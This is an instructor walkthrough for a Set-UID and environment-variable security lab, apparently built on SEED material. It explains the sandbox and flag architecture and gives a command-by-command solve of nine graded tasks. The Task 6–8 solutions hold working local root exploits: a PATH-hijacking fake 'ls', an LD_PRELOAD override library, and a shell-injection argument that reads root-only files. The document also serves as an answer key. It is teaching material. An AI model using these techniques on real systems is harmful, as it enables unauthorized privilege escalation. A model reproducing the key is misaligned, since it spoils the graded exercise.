# Walkthrough & Architecture — Environment Variables and Set-UID Programs

This document is for **you (the instructor)**, not the students. It has
two parts:

1. **Architecture** — how the whole package fits together and why it's
   built the way it is.
2. **Walkthrough** — a full solve of all 9 tasks, command by command,
   so you can test-run the lab yourself before assigning it.

---

## Part 1 — Architecture

### 1.1 The three files CyberRangeCZ Platform actually reads

| File | Role |
|---|---|
| `topology.yml` | What machine(s) get created in OpenStack (image, flavor, network). |
| `variables.yml` | APG ("Automated Pool Generation") variables — the platform generates one random value per variable, **per sandbox**, before provisioning runs. |
| `training.json` | The levels the student sees: intro, access, then 9 graded tasks, each with content, hints, point value, and the *name* of the APG variable that holds the correct answer. |

`provisioning/` is not read by the platform directly — it's handed to
Ansible, which runs *inside* each freshly-created sandbox, with the
`variables.yml` values injected as extra vars. That's the mechanism
that turns "one training definition" into "N sandboxes with N
different secret flags."

### 1.2 Data flow for one flag, end to end

Take Task 6 as the concrete example:

```
variables.yml               training.json                  Ansible (provisioning/)
───────────────             ───────────────                ────────────────────────
secret_t6:                  Task 6 level:                  protected_task6.txt.j2:
  type: password      ──▶     answer_variable_name:  ──▶     FLAG-T6:{{ secret_t6 }}
  length: 12                    "secret_t6"                        │
                                 variant_answers: true              ▼
                                                             rendered to
                                                             /root/protected_task6.txt
                                                             (mode 0600, owned root)
```

1. Platform generates `secret_t6 = "aB3xQ..."` for this sandbox only.
2. It stores that value as the "correct answer" for Task 6, scoped to
   this sandbox (that's what `variant_answers: true` +
   `answer_variable_name` do).
3. It also hands `secret_t6` to Ansible as a variable, which the
   `protected_task6.txt.j2` template uses to write
   `/root/protected_task6.txt` — readable only by root.
4. The student can't read that file directly. They have to exploit
   the PATH-hijackable Set-UID binary (also deployed by provisioning)
   to get root long enough to `cat` it.
5. Whatever they submit is checked against *this sandbox's*
   `secret_t6` — not some fixed string in `training.json` — so a
   flag copy-pasted from another student's sandbox will never match.

The same pattern repeats for every task; only *where* the secret ends
up differs (an environment variable for Tasks 1–5, a protected file
for Tasks 6–8, a line appended to a file for Task 9).

### 1.3 Why there's a custom sudo wrapper instead of real sudo

The stock SEED VM gives the `seed` account full, passwordless sudo —
that's fine for self-study, but it would let a student just
`sudo cat /root/protected_task6.txt` and skip the actual exploit.

So this package:
- strips whatever blanket sudo grant the base image ships with
  (`playbook.yml`, the "Remove the stock SEED VM's blanket sudo"
  tasks), and
- replaces it with **one** narrow, auditable privilege: a NOPASSWD
  sudo rule that lets `seed` run exactly one script,
  `/usr/local/sbin/make_setuid_root <root|user1> <path>`
  (`provisioning/files/make_setuid_root`).

That script is the only way a student can turn a binary into a
Set-UID program, and it refuses anything outside `/home/seed/lab/`,
any file not already owned by `seed`, and any symlink. It exists
purely so students can still do the legitimate "make my own compiled
program Set-UID" step the lab requires, without being able to touch
anything else as root.

**You must verify this actually holds** after provisioning a real
sandbox — run `sudo -l -U seed` as root and confirm `make_setuid_root`
is the *only* thing listed. The playbook's sudo-stripping step greps
for the most common pattern SEED images use; if your specific image
grants sudo a different way (group membership, a different file), the
stripping step won't catch it and you'll need to adjust the playbook.

### 1.4 What's "pre-baked" vs. what the student builds

| Task | Student compiles it? | Student makes it Set-UID? | Where the secret lives |
|---|---|---|---|
| 1 | — | — | env var, preset system-wide (that's the whole task) |
| 2 | ✅ (`task2_fork_env.c`) | — | set internally by the program via `setenv()`, pre-`fork()` |
| 3 | ✅ (`task3_execve_env.c`) | — | set internally by the program via `setenv()`, pre-`execve()` |
| 4 | ✅ (`task4_system_env.c`) | — | set internally by the program via `setenv()`, pre-`system()` |
| 5 | ✅ (`task5_setuid_printenv.c`) | ✅ (as root) | embedded in the binary, only printed once `geteuid()==0` |
| 6 | ✅ (`task6_vulnerable_ls.c`) | ✅ (as root) | `/root/protected_task6.txt` |
| 7 | ✅ (`task7_vuln.c`, twice) | ✅ (once as root, once as `user1`) | `/root/protected_task7.txt` |
| 8 | ✅ (`task8_safe_reader.c`) | ✅ (as root) | `/root/protected_task8.txt` |
| 9 | ✅ (`task9_capleak.c`) | ✅ (as root) | `/root/.task9_secret` (0600), appended to `/var/lib/task9/protected.txt` |

Provisioning only pre-installs things a sysadmin would have installed
*before* the student ever logged in: the stub `liblicense.so` for Task
7, the `user1` test account, the protected flag files, and the sudo
wrapper. Everything with actual vulnerable logic, the student writes
and compiles themselves — that's deliberate, it's what makes this a
*lab* and not just "run this binary."

**Important for all of Tasks 1–5:** none of these five tokens are ever
exported in the student's login shell. Each one is either the single
Task-1 variable (deliberately preset, since reading it *is* the task),
or set internally by that task's own program right before the
mechanism it's demonstrating runs. This was a real bug in an earlier
version of this package — `/etc/profile.d/99-training-env.sh` used to
export all five at login, so a single `env`/`printenv` immediately
after logging in revealed four flags at once, with zero interaction.
If you ever add a new environment-variable task, do **not** repeat
that pattern: keep the secret inside the task's own program, never in
a shell init file.

### 1.5 Why a single host

All nine tasks are **local** privilege-escalation exercises — nothing
here involves scanning a second machine or moving across a network, so
one `seed` host (flavor `m1.medium`) is sufcient. Contrast with
`library-junior-hacker`, which genuinely needs attacker + server +
client + router because it's a network-recon scenario.

---

## Part 2 — Full walkthrough (instructor solve)

Everything below assumes you're logged in as `seed` on the provisioned
sandbox, in a fresh shell (so `/etc/profile.d/99-training-env.sh` has
already run and exported `TRAINING_ID` — that is the ONLY token preset
in your shell; `LAB_TOKEN_T2`...`LAB_TOKEN_T5` are each set internally by
their own task's program, not by your login shell — see "A fixed bug"
below if that looks unfamiliar).

> **A fixed bug, for context:** an earlier version of this training
> exported `LAB_TOKEN_T2`...`LAB_TOKEN_T5` system-wide at login, which
> meant a single `env`/`printenv` right after logging in revealed all
> four flags at once, before opening a single task. That's fixed: each
> of those four tasks' own program now calls `setenv()` on its token
> itself, right before doing the fork/execve/system/Set-UID step it's
> teaching — so the token never touches your login shell's environment,
> and `env`/`printenv` shows nothing task-related. You have to actually
> compile and run (or at least read) each task's own program to get its
> flag. Task 9 had the same problem in a different form (its flag was a
> literal string sitting in the given `.c` source, readable by `cat`
> with zero exploitation) — that's fixed too: the real secret now lives
> in `/root/.task9_secret` (root-owned, mode 0600), which the program
> can only read during the brief window it's still genuinely running as
> root, before it drops privilege.

### Task 1 — Manipulating Environment Variables (1 pt)

```bash
printenv TRAINING_ID
```

That value is the flag. (`env | grep TRAINING_ID` works too.)

### Task 2 — Parent → Child inheritance (2 pts)

```bash
cd ~/lab/task2
gcc -o envcopy task2_fork_env.c
./envcopy child  > child.out
./envcopy parent > parent.out
diff child.out parent.out     # identical: both have the full environment
grep LAB_TOKEN_T2 child.out
```

**Why:** `fork()` duplicates the entire process image, environment
included. Nothing special has to happen for env vars to survive a
`fork()` — that's the point of the comparison. (The token is set by
`envcopy` itself, via `setenv()`, right before it calls `fork()` — it's
not in your shell's environment at all until this program sets it.)

### Task 3 — `execve()` and envp (2 pts)

```bash
cd ~/lab/task3
gcc -o execenv task3_execve_env.c
./execenv no-envp     # LAB_TOKEN_T3 is absent
./execenv with-envp   # LAB_TOKEN_T3 is present
```

**Why:** `execve(path, argv, envp)` takes `envp` as an explicit third
argument. Pass `NULL` → the new program gets an empty environment.
Pass `environ` → it gets whatever the caller passed, verbatim.
Nothing is "inherited" automatically the way `fork()` does it.

### Task 4 — `system()` (1 pt)

```bash
cd ~/lab/task4
gcc -o sysenv task4_system_env.c
./sysenv | grep LAB_TOKEN_T4
```

**Why:** `system(cmd)` is implemented as
`execl("/bin/sh", "sh", "-c", cmd, NULL)`. That `execl()` call passes
the *current* environment to `/bin/sh`, which passes it on to whatever
it runs — here, `/usr/bin/env`.

### Task 5 — Set-UID inherits the caller's env (2 pts)

```bash
cd ~/lab/task5
gcc -o setuid_printenv task5_setuid_printenv.c
./setuid_printenv              # run it BEFORE the next step: no flag yet
sudo /usr/local/sbin/make_setuid_root root $(pwd)/setuid_printenv

export ANY_NAME=hello
export PATH=$PATH            # already set, re-exporting is harmless
export LD_LIBRARY_PATH=$LD_LIBRARY_PATH

./setuid_printenv | grep -E 'LAB_TOKEN_T5|ANY_NAME|^PATH='
```

**Why:** the Set-UID program's process is still created by *your*
shell via `fork()`+`exec()`. It runs with root's **privileges**, but
with **your** environment — PATH, LD_LIBRARY_PATH, ANY_NAME, all of
it. The program only prints its embedded `LAB_TOKEN_T5` once
`geteuid() == 0`, i.e. once the Set-UID step has genuinely taken
effect — run it before that step and it tells you so instead. That a
privileged process can be handed attacker-controlled environment
variables is the root cause of Tasks 6–7.

### Task 6 — PATH hijack (4 pts)

```bash
cd ~/lab/task6
gcc -o vulnerable_ls task6_vulnerable_ls.c
sudo /usr/local/sbin/make_setuid_root root $(pwd)/vulnerable_ls

mkdir -p /tmp/evil
cat > /tmp/evil/ls << 'EOF'
#!/bin/sh
cat /root/protected_task6.txt
EOF
chmod +x /tmp/evil/ls

PATH=/tmp/evil:$PATH ./vulnerable_ls
```

**Why:** `system("ls")` → `/bin/sh -c "ls"`. The shell resolves the
*bare word* `ls` by searching `PATH`, which you control. Point `PATH`
at a directory with your own `ls` first, and the Set-UID-root process
executes **your** script with root's privileges.

> If your script doesn't come up as root, check what `/bin/sh` points
> to on this image — some shells (e.g. `dash` on Ubuntu 16.04+) detect
> they're running in a Set-UID context and drop privileges on their
> own as a countermeasure. If that happens, either give your script a
> `#!/bin/zsh` (or whatever non-hardened shell is available) shebang,
> or re-point `/bin/sh` for testing purposes, exactly as the original
> SEED handout describes for this exact situation.

### Task 7 — LD_PRELOAD and secure-execution mode (4 pts)

```bash
cd ~/lab/task7
gcc -o licensed_reader task7_vuln.c -llicense
cp licensed_reader licensed_reader_root
cp licensed_reader licensed_reader_user1
sudo /usr/local/sbin/make_setuid_root root  $(pwd)/licensed_reader_root
sudo /usr/local/sbin/make_setuid_root user1 $(pwd)/licensed_reader_user1

cat > evil.c << 'EOF'
int check_license(void) { return 1; }
EOF
gcc -fPIC -shared -o evil.so evil.c

# Case A: you (seed) run the root-owned copy
LD_PRELOAD=$(pwd)/evil.so ./licensed_reader_root
# -> "License check failed." (LD_PRELOAD dropped)

# Case B: you (seed) run the user1-owned copy
LD_PRELOAD=$(pwd)/evil.so ./licensed_reader_user1
# -> "License check failed." (LD_PRELOAD dropped here too)

# Case C: user1 runs their OWN copy
cat ~/lab/task7/user1_password.txt      # get the password
su user1
LD_PRELOAD=/home/seed/lab/task7/evil.so /home/seed/lab/task7/licensed_reader_user1
# -> prints /root/protected_task7.txt   <-- this is the one that works
exit
```

**Why (the nuance this task is built to teach):** the dynamic linker
enables *secure-execution mode* whenever a process's real and
effective IDs differ — i.e. whenever a genuine privilege change is
happening — and in that mode it silently drops `LD_PRELOAD` and
`LD_LIBRARY_PATH`. Both Case A (seed → root) and Case B (seed → user1)
are genuine privilege changes, so both get the override dropped.
Case C is different: `user1` running a binary *owned by user1* doesn't
change anybody's effective privilege at all (ruid == euid == user1),
so there's no privilege boundary for the linker to defend, and
`LD_PRELOAD` behaves completely normally. **The real lesson:** the
danger isn't "root" specifically — it's whether invoking the binary
actually elevates you.

### Task 8 — `system()` vs `execve()`: shell injection (3 pts)

```bash
cd ~/lab/task8
gcc -o safe_reader task8_safe_reader.c
sudo /usr/local/sbin/make_setuid_root root $(pwd)/safe_reader

./safe_reader "nonexistent; cat /root/protected_task8.txt"
```

**Why:** the program builds the string
`"/bin/cat " + argv[1]` and hands it to `system()`, which runs it as
`/bin/sh -c "<string>"`. The shell parses `;`, `&&`, `|`, backticks,
`$()` etc. as shell syntax — so anything you put in `argv[1]` is
interpreted by the shell, not treated as a literal filename. Vince's
"it never writes, so it's safe" reasoning misses that `system()`
itself is the attack surface, independent of what the C code does
with the result.

### Task 9 — Capability leaking (1 pt)

```bash
cd ~/lab/task9
cat /root/.task9_secret          # try this first: permission denied
gcc -o capleak task9_capleak.c
sudo /usr/local/sbin/make_setuid_root root $(pwd)/capleak

./capleak
cat /var/lib/task9/protected.txt
```

**Why:** the program opens `/var/lib/task9/protected.txt`
(`O_RDWR|O_APPEND`) *and* reads `/root/.task9_secret` (root-owned, mode
0600) while still running as root, *then* calls `setuid(getuid())` to
permanently drop its privilege, *then* `fork()`s. `setuid()` changes
the process's user ID, but it has **no effect on already-open file
descriptors or on data already read into memory** — the child keeps a
writable fd to a file it could never have opened on its own, and
already has the secret value it could never have read on its own.
That's "capability leaking": the capability outlives the privilege
that justified it. A Set-UID program must close or sanitize such
descriptors (and avoid holding onto data read under elevated
privilege) *before* dropping privilege, not just drop the UID and
assume everything downstream is now safe.

---

## Summary table (for your own quick reference while grading)

| Task | Points | Flag location |
|---|---|---|
| 1 | 1 | `$TRAINING_ID` (the only token preset in the login shell) |
| 2 | 2 | printed by `envcopy` itself (sets `LAB_TOKEN_T2` internally, pre-fork) |
| 3 | 2 | printed by `execenv` itself, only in `with-envp` mode |
| 4 | 1 | printed by `sysenv` itself (sets `LAB_TOKEN_T4` internally, pre-`system()`) |
| 5 | 2 | printed by `setuid_printenv`, only once it's genuinely running as Set-UID root |
| 6 | 4 | `/root/protected_task6.txt` (via PATH hijack) |
| 7 | 4 | `/root/protected_task7.txt` (via LD_PRELOAD, user1-as-user1 case) |
| 8 | 3 | `/root/protected_task8.txt` (via `;` shell injection) |
| 9 | 1 | appended line in `/var/lib/task9/protected.txt` |
| **Total** | **20** | |
